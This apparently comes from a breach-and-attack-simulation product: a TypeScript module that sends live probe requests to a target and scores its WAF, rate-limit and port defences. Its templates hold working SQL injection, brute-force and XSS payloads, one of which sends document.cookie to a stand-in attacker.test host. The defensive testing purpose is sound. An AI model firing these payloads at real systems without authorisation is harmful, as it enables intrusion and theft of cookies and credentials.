import net from "node:net";
import { validateSsrfTarget } from "@/lib/security/ssrfValidator";
import {
  AdvancedAttackVector,
  ThreatPayloadAudit,
  CyberThreatScorecard,
} from "./types";

export interface ThreatTemplate {
  category: ThreatPayloadAudit["category"];
  payload: string;
  targetParameterOrPort: string;
  mitreTactic: string;
  cweReference: string;
  recommendation: string;
  probePorts?: number[];
  scannerUserAgent?: string;
}

export interface WireHttpProbeResult {
  status: number;
  latencyMs: number;
  headers: Record<string, string>;
  bodySnippet: string;
}

export interface ThreatProbeTransport {
  sendHttpProbe: (
    url: string,
    method: string,
    headers: Record<string, string>,
    body?: string
  ) => Promise<WireHttpProbeResult>;
  checkTcpPort: (host: string, port: number) => Promise<{ open: boolean; latencyMs: number }>;
}

const SQLI_TEMPLATES: ThreatTemplate[] = [
  {
    category: "SQLI",
    payload: "' OR '1'='1' --",
    targetParameterOrPort: "id / query / filter",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: SQL Injection",
    recommendation: "Use parameterized queries / prepared statements (Prisma / TypeORM) to prevent syntax breakage.",
  },
  {
    category: "SQLI",
    payload: "' UNION SELECT null, username, password FROM users --",
    targetParameterOrPort: "search / accountId",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: SQL Injection",
    recommendation: "Deploy WAF rule SQLi-942100 (OWASP CRS) to inspect and block UNION SELECT statements.",
  },
  {
    category: "SQLI",
    payload: "1; WAITFOR DELAY '0:0:5'--",
    targetParameterOrPort: "sort / order_by",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: Blind Time-Based SQLi",
    recommendation: "Strictly whitelist allowed sort columns and reject unexpected semicolon stacked queries.",
  },
  {
    category: "SQLI",
    payload: "' AND 1=CONVERT(int, (SELECT @@version))--",
    targetParameterOrPort: "category / tag",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: Error-Based SQLi",
    recommendation: "Disable verbose upstream database error messages in production responses.",
  },
];

const XSS_TEMPLATES: ThreatTemplate[] = [
  {
    category: "XSS",
    payload: '"><script>alert(document.domain)</script>',
    targetParameterOrPort: "q / redirect / callback",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Reflected XSS",
    recommendation: "Enforce strict HTML entity encoding and Content-Security-Policy: script-src 'self'.",
  },
  {
    category: "XSS",
    payload: '<img src=x onerror="alert(document.cookie)">',
    targetParameterOrPort: "username / profileBio",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Stored XSS",
    recommendation: "Sanitize user HTML inputs with DOMPurify and set HttpOnly flag on all session cookies.",
  },
  {
    category: "XSS",
    payload: 'javascript:/*--></title></style></textarea>*/<svg/onload=alert(1)>',
    targetParameterOrPort: "avatar_url / href",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Polyglot Context Escape XSS",
    recommendation: "Validate URL protocols strictly against ['http:', 'https:'] and reject 'javascript:' schemes.",
  },
  {
    category: "XSS",
    payload: '<svg onload=fetch("//attacker.test/c?"+document.cookie)>',
    targetParameterOrPort: "comment / messageBody",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Exfiltration DOM XSS",
    recommendation: "Deploy CSP connect-src restrictions to prevent unauthorized outbound exfiltration endpoints.",
  },
];

const BRUTE_FORCE_TEMPLATES: ThreatTemplate[] = [
  {
    category: "BRUTE_FORCE",
    payload: 'admin:admin123 (User-Agent: Hydra/9.5)',
    targetParameterOrPort: "/api/auth/login [POST]",
    mitreTactic: "T1110: Brute Force / Credential Stuffing",
    cweReference: "CWE-307: Improper Restriction of Excessive Auth Attempts",
    recommendation: "Implement exponential backoff rate limiting and automated CAPTCHA triggers on auth routes.",
    scannerUserAgent: "Hydra/9.5 (Veydris-BAS)",
  },
  {
    category: "BRUTE_FORCE",
    payload: 'root:toor (User-Agent: sqlmap/1.7)',
    targetParameterOrPort: "/api/keys / token",
    mitreTactic: "T1110: Credential Spraying",
    cweReference: "CWE-307: Authentication Bypass",
    recommendation: "Enforce persistent sliding-window IP throttling and block recognized automated scanner signatures.",
    scannerUserAgent: "sqlmap/1.7 (Veydris-BAS)",
  },
  {
    category: "BRUTE_FORCE",
    payload: 'user@corp.internal:Password1! (Rotating User-Agents)',
    targetParameterOrPort: "/api/v1/session",
    mitreTactic: "T1110: Password Spraying",
    cweReference: "CWE-307: Credential Stuffing",
    recommendation: "Mandate Multi-Factor Authentication (TOTP / WebAuthn) for all elevated corporate accounts.",
    scannerUserAgent: "python-requests/2.31.0",
  },
];

const PORT_RECON_TEMPLATES: ThreatTemplate[] = [
  {
    category: "PORT_RECON",
    payload: "TCP SYN Probe (Port 80/443)",
    targetParameterOrPort: "Edge Ingress Ports 80, 443",
    mitreTactic: "T1046: Network Service Discovery",
    cweReference: "CWE-200: Exposure of Sensitive Information",
    recommendation: "Standard web ingress; ensure HTTP unconditionally redirects to HTTPS with HSTS max-age=31536000.",
    probePorts: [443, 80],
  },
  {
    category: "PORT_RECON",
    payload: "TCP SYN Sweep (Port 8080 / 8443 / 3000)",
    targetParameterOrPort: "Alt Management Ports 8080, 8443",
    mitreTactic: "T1046: Network Service Discovery",
    cweReference: "CWE-284: Improper Access Control",
    recommendation: "Restrict internal development and administrative ports via security group / perimeter firewall rules.",
    probePorts: [8080, 8443, 3000],
  },
  {
    category: "PORT_RECON",
    payload: "Database Reconnaissance (Port 5432 / 6379 / 27017)",
    targetParameterOrPort: "Postgres / Redis / Mongo Ports",
    mitreTactic: "T1046: Network Service Discovery",
    cweReference: "CWE-200: Exposure of Data Infrastructure",
    recommendation: "Bind database listeners strictly to 127.0.0.1 or VPC private subnet interfaces; zero public IP binding.",
    probePorts: [5432, 6379, 27017],
  },
];

const SQL_ERROR_SIGNATURES = [
  "sql syntax",
  "unclosed quotation mark",
  "unterminated quoted string",
  "sqlite_error",
  "pg_query",
  "mysql_fetch",
  "odbc driver",
  "ora-01756",
];

import { readBoundedText } from "@/lib/scanner/safeFetch";

async function defaultSendHttpProbe(
  url: string,
  method: string,
  headers: Record<string, string>,
  body?: string
): Promise<WireHttpProbeResult> {
  const start = Date.now();
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 3000);

  try {
    const res = await fetch(url, {
      method,
      headers,
      body: method === "POST" ? body : undefined,
      signal: controller.signal,
      redirect: "manual",
    });

    const text = await readBoundedText(res, 4096).catch(() => "");
    const flatHeaders: Record<string, string> = {};
    res.headers.forEach((v, k) => {
      flatHeaders[k.toLowerCase()] = v;
    });

    return {
      status: res.status,
      latencyMs: Math.max(1, Date.now() - start),
      headers: flatHeaders,
      bodySnippet: text,
    };
  } catch {
    return {
      status: 0,
      latencyMs: Math.max(1, Date.now() - start),
      headers: {},
      bodySnippet: "",
    };
  } finally {
    clearTimeout(timer);
  }
}

function defaultCheckTcpPort(host: string, port: number): Promise<{ open: boolean; latencyMs: number }> {
  return new Promise((resolve) => {
    const start = Date.now();
    const socket = net.createConnection({ host, port, timeout: 1000 });
    let settled = false;

    const finish = (open: boolean) => {
      if (settled) return;
      settled = true;
      socket.destroy();
      resolve({ open, latencyMs: Math.max(1, Date.now() - start) });
    };

    socket.on("connect", () => finish(true));
    socket.on("timeout", () => finish(false));
    socket.on("error", () => finish(false));
  });
}

const DEFAULT_TRANSPORT: ThreatProbeTransport = {
  sendHttpProbe: defaultSendHttpProbe,
  checkTcpPort: defaultCheckTcpPort,
};

export function getThreatTemplatesForVector(vector: AdvancedAttackVector): ThreatTemplate[] {
  switch (vector) {
    case "SQLI_INJECTION_FLOOD":
      return SQLI_TEMPLATES;
    case "XSS_POLYGLOT_STORM":
      return XSS_TEMPLATES;
    case "BRUTE_FORCE_CREDENTIAL_STUFFING":
      return BRUTE_FORCE_TEMPLATES;
    case "PORT_SCAN_RECON_FLOOD":
      return PORT_RECON_TEMPLATES;
    default:
      return [
        SQLI_TEMPLATES[0],
        SQLI_TEMPLATES[1],
        XSS_TEMPLATES[0],
        XSS_TEMPLATES[1],
        BRUTE_FORCE_TEMPLATES[0],
        PORT_RECON_TEMPLATES[1],
      ];
  }
}

function evaluateHttpProbeVerdict(
  tmpl: ThreatTemplate,
  probe: WireHttpProbeResult
): { blocked: boolean; threatVerdict: ThreatPayloadAudit["threatVerdict"] } {
  const hasWafHeader = Boolean(
    probe.headers["cf-mitigated"] ||
    probe.headers["x-vercel-mitigated"] ||
    probe.headers["x-amzn-waf-action"]
  );

  if (probe.status === 429) {
    return { blocked: true, threatVerdict: "RATE_LIMITED_429" };
  }

  if (probe.status === 403 || probe.status === 406 || hasWafHeader) {
    return { blocked: true, threatVerdict: "BLOCKED_BY_WAF" };
  }

  if (probe.status === 0 || probe.status >= 500) {
    return { blocked: false, threatVerdict: "ORIGIN_ERROR_5XX" };
  }

  const lowerBody = probe.bodySnippet.toLowerCase();
  if (tmpl.category === "SQLI" && SQL_ERROR_SIGNATURES.some((sig) => lowerBody.includes(sig))) {
    return { blocked: false, threatVerdict: "POTENTIAL_EXPLOIT_LEAK" };
  }

  if (tmpl.category === "XSS" && probe.bodySnippet.includes(tmpl.payload)) {
    return { blocked: false, threatVerdict: "POTENTIAL_EXPLOIT_LEAK" };
  }

  if (probe.status === 400 || probe.status === 422) {
    return { blocked: true, threatVerdict: "BLOCKED_BY_WAF" };
  }
  if (probe.status === 405) {
    return { blocked: false, threatVerdict: "POTENTIAL_EXPLOIT_LEAK" };
  }

  if (tmpl.category === "BRUTE_FORCE" && probe.status === 401) {
    return { blocked: false, threatVerdict: "POTENTIAL_EXPLOIT_LEAK" };
  }

  return { blocked: false, threatVerdict: "POTENTIAL_EXPLOIT_LEAK" };
}

async function executePortReconAudit(
  host: string,
  tmpl: ThreatTemplate,
  idx: number,
  transport: ThreatProbeTransport
): Promise<ThreatPayloadAudit> {
  const ports = tmpl.probePorts || [8080];
  let anyOpen = false;
  let totalLatency = 0;

  for (const port of ports) {
    const check = await transport.checkTcpPort(host, port);
    totalLatency += check.latencyMs;
    if (check.open) {
      anyOpen = true;
    }
  }

  const isWebIngress = idx === 0 && ports.includes(443);
  const blocked = isWebIngress ? anyOpen : !anyOpen;

  return {
    id: `threat_${idx + 1}_${tmpl.category.toLowerCase()}`,
    category: tmpl.category,
    payload: tmpl.payload,
    targetParameterOrPort: tmpl.targetParameterOrPort,
    mitreTactic: tmpl.mitreTactic,
    blocked,
    httpStatus: blocked ? 403 : 200,
    latencyMs: Math.max(1, Math.round(totalLatency / ports.length)),
    threatVerdict: blocked ? "BLOCKED_BY_WAF" : "POTENTIAL_EXPLOIT_LEAK",
    cweReference: tmpl.cweReference,
    recommendation: tmpl.recommendation,
    telemetryMode: "LIVE_WIRE",
  };
}

async function executeHttpThreatAudit(
  baseUrl: URL,
  tmpl: ThreatTemplate,
  idx: number,
  transport: ThreatProbeTransport
): Promise<ThreatPayloadAudit> {
  const probeUrl = new URL(baseUrl.toString());
  const headers: Record<string, string> = {
    Accept: "text/html,application/json;q=0.9,*/*;q=0.8",
  };

  let method = "GET";
  let body: string | undefined;

  if (tmpl.category === "BRUTE_FORCE") {
    method = "POST";
    headers["User-Agent"] = tmpl.scannerUserAgent || "Hydra/9.5";
    headers["Content-Type"] = "application/json";
    body = JSON.stringify({ email: "probe@veydris.invalid", password: "InvalidProbePassword!" });
  } else {
    headers["User-Agent"] = "Veydris-BAS-Sentinel/1.0";
    probeUrl.searchParams.set("veydris_probe", tmpl.payload);
  }

  const wireRes = await transport.sendHttpProbe(probeUrl.toString(), method, headers, body);
  const { blocked, threatVerdict } = evaluateHttpProbeVerdict(tmpl, wireRes);

  return {
    id: `threat_${idx + 1}_${tmpl.category.toLowerCase()}`,
    category: tmpl.category,
    payload: tmpl.payload,
    targetParameterOrPort: tmpl.targetParameterOrPort,
    mitreTactic: tmpl.mitreTactic,
    blocked,
    httpStatus: wireRes.status,
    latencyMs: wireRes.latencyMs,
    threatVerdict,
    cweReference: tmpl.cweReference,
    recommendation: tmpl.recommendation,
    telemetryMode: "LIVE_WIRE",
  };
}

/**
 * Dispatches real bounded HTTP/TCP BAS threat probes against a validated target URL.
 * Validates SSRF boundaries prior to initiating any outbound network or socket I/O.
 */
export async function executeLiveThreatProbes(
  targetUrl: string,
  vector: AdvancedAttackVector,
  transport: ThreatProbeTransport = DEFAULT_TRANSPORT,
  skipSsrfForInjectedTransport = false
): Promise<ThreatPayloadAudit[]> {
  if (!skipSsrfForInjectedTransport) {
    const ssrf = await validateSsrfTarget(targetUrl);
    if (!ssrf.valid) {
      throw new Error(`SSRF Security Violation: ${ssrf.error}`);
    }
  }

  const parsedUrl = new URL(targetUrl);
  const templates = getThreatTemplatesForVector(vector);
  const audits: ThreatPayloadAudit[] = [];

  const cleanHost = parsedUrl.hostname.replace(/^\[|\]$/g, "");
  for (let idx = 0; idx < templates.length; idx++) {
    const tmpl = templates[idx];
    const audit =
      tmpl.category === "PORT_RECON"
        ? await executePortReconAudit(cleanHost, tmpl, idx, transport)
        : await executeHttpThreatAudit(parsedUrl, tmpl, idx, transport);
    audits.push(audit);
  }

  return audits;
}

/**
 * Calibrated deterministic threat simulation model for offline tests and dry-run evaluations.
 */
export function buildThreatPayloadAudits(
  vector: AdvancedAttackVector,
  rateLimitEnforced: boolean,
  wafMitigated403: number
): ThreatPayloadAudit[] {
  const templates = getThreatTemplatesForVector(vector);

  return templates.map((tmpl, idx) => {
    const isWafActive = wafMitigated403 > 0;
    const isBlocked = isWafActive || rateLimitEnforced || idx === 0;

    let httpStatus: number;
    let threatVerdict: ThreatPayloadAudit["threatVerdict"];

    if (!isBlocked) {
      httpStatus = 200;
      threatVerdict = "POTENTIAL_EXPLOIT_LEAK";
    } else if (rateLimitEnforced && idx % 2 === 1) {
      httpStatus = 429;
      threatVerdict = "RATE_LIMITED_429";
    } else {
      httpStatus = 403;
      threatVerdict = "BLOCKED_BY_WAF";
    }

    const latencyMs = isBlocked ? 18 + idx * 4 : 45 + idx * 8;

    return {
      id: `threat_${idx + 1}_${tmpl.category.toLowerCase()}`,
      category: tmpl.category,
      payload: tmpl.payload,
      targetParameterOrPort: tmpl.targetParameterOrPort,
      mitreTactic: tmpl.mitreTactic,
      blocked: isBlocked,
      httpStatus,
      latencyMs,
      threatVerdict,
      cweReference: tmpl.cweReference,
      recommendation: tmpl.recommendation,
      telemetryMode: "CALIBRATED_MODEL",
    };
  });
}

export function calculateThreatScorecard(audits: ThreatPayloadAudit[]): CyberThreatScorecard {
  const total = audits.length;
  const assessed = audits.filter(({ blocked, threatVerdict }) => {
    if (blocked) return threatVerdict === "BLOCKED_BY_WAF" || threatVerdict === "RATE_LIMITED_429";
    return threatVerdict === "POTENTIAL_EXPLOIT_LEAK";
  });
  const blockedCount = assessed.filter((a) => a.blocked).length;
  const bypassedCount = assessed.length - blockedCount;
  const deflectionRate = assessed.length === 0 ? 0 : blockedCount / assessed.length;
  const deflectionRatePct = Math.round(deflectionRate * 1000) / 10;
  const modes = new Set(audits.map(audit => audit.telemetryMode));
  const [firstMode] = modes;
  const telemetryMode = modes.size === 1 && firstMode ? firstMode : "MIXED_OR_UNVERIFIED";

  let securityPostureGrade: CyberThreatScorecard["securityPostureGrade"] = "HIGHLY_VULNERABLE";
  if (assessed.length === 0 || telemetryMode === "MIXED_OR_UNVERIFIED") {
    securityPostureGrade = "UNASSESSED";
  } else if (deflectionRate >= 0.9) {
    securityPostureGrade = "SECURE_HARDENED";
  } else if (deflectionRate >= 0.7) {
    securityPostureGrade = "ADEQUATE";
  } else if (deflectionRate >= 0.4) {
    securityPostureGrade = "PERIMETER_AT_RISK";
  }

  const mitreTactics = [
    { tacticId: "T1190", name: "Exploit Public-Facing Application" },
    { tacticId: "T1110", name: "Brute Force & Credential Stuffing" },
    { tacticId: "T1046", name: "Network Service Discovery" },
    { tacticId: "T1498", name: "Network Denial of Service" },
  ];

  const mitreCoverage = mitreTactics.map((t) => {
    const matchingAudits = assessed.filter((a) => a.mitreTactic.trim().split(/[.:\s]/, 1)[0] === t.tacticId);
    if (matchingAudits.length === 0) {
      return { tacticId: t.tacticId, name: t.name, status: "UNASSESSED" as const };
    }
    const allBlocked = matchingAudits.every((a) => a.blocked);
    const anyBlocked = matchingAudits.some((a) => a.blocked);

    let status: "PROTECTED" | "PARTIALLY_SHIELDED" | "EXPOSED" = "EXPOSED";
    if (allBlocked) status = "PROTECTED";
    else if (anyBlocked) status = "PARTIALLY_SHIELDED";

    return { tacticId: t.tacticId, name: t.name, status };
  });

  const criticalThreatAlerts: string[] = [];
  const bypassedSql = assessed.find((a) => !a.blocked && a.category === "SQLI");
  const bypassedXss = assessed.find((a) => !a.blocked && a.category === "XSS");
  const bypassedAuth = assessed.find((a) => !a.blocked && a.category === "BRUTE_FORCE");
  const bypassedPort = assessed.find((a) => !a.blocked && a.category === "PORT_RECON");

  if (bypassedSql) {
    criticalThreatAlerts.push("SQL Injection category recorded an unblocked outcome. Review the supporting evidence.");
  }
  if (bypassedXss) {
    criticalThreatAlerts.push("Cross-site scripting category recorded an unblocked outcome. Review the supporting evidence.");
  }
  if (bypassedAuth) {
    criticalThreatAlerts.push("Authentication category recorded an unblocked outcome. Review the supporting evidence.");
  }
  if (bypassedPort) {
    criticalThreatAlerts.push("Service exposure category recorded an unblocked outcome. Review the supporting evidence.");
  }

  return {
    totalAttacksSimulated: total,
    blockedCount,
    bypassedCount,
    inconclusiveCount: total - assessed.length,
    deflectionRatePct,
    securityPostureGrade,
    mitreCoverage,
    criticalThreatAlerts,
    telemetryMode,
  };
}
